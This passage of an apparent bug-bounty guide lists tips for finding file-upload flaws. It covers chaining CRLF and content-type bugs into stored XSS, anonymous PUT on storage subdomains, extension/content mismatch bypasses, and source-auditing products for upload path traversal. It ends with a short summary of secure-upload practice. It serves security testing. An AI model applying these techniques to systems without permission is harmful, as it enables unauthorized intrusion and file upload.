16. When two low-severity primitives exist (CRLF injection plus an image served as HTML), ask whether they compose; cookie injection plus content-type confusion is stored XSS.
17. After subdomain enumeration, test PUT, DELETE and PATCH on every discovered host; object-storage-backed subdomains (S3, MinIO, GCS, Azure Blob) frequently accept anonymous PUT, which is arbitrary upload on the target's own domain.
18. Hunt forgotten development or test upload endpoints on large legacy estates: `upload.php`, `fileupload.asp`, vendor demo forms and ColdFusion wizard handlers survive for years unpatched and accept unauthenticated uploads.
19. One bug, many hosts: when a vendor upload utility appears on one host of a large estate, grep and probe all other hosts for the same path before closing the round.
20. For every upload component, enumerate which of the four validation layers is actually enforced: extension allowlist, MIME type check, magic-byte validation, and server-side content re-encoding. Most applications enforce one or two of four, and the gap between layers is the bypass.
21. Test restrictions by mismatching extension and content: rename a blocked `.svg` to an allowed `.png` while keeping SVG content; servers that validate the extension but not the content process and render it.
22. Identify enterprise open-source products on the surface (DotCMS, Drupal, WordPress plugins), then audit their source for upload path traversal; a 0day in a deployed product is a direct finding. Workflow: attribute the product, clone the source, audit the upload handlers, test on the target, and use CVE-2022-26352 as a known DotCMS traversal to calibrate.
23. Inventory every upload surface, not only the profile or avatar: chat attachments, support ticket uploads, import and export, bulk CSV and template uploads each have independent validation paths, and the weakest path is the one tested last.

## Summary

Secure uploads are a pipeline property. Enforce strict type, size and header controls,
transform or strip active content, never execute or inline-render untrusted uploads, and
keep storage private with controlled signed access. Test the pipeline the same way: upload,
retrieve, diff, then prove which consumer executed what against whom.
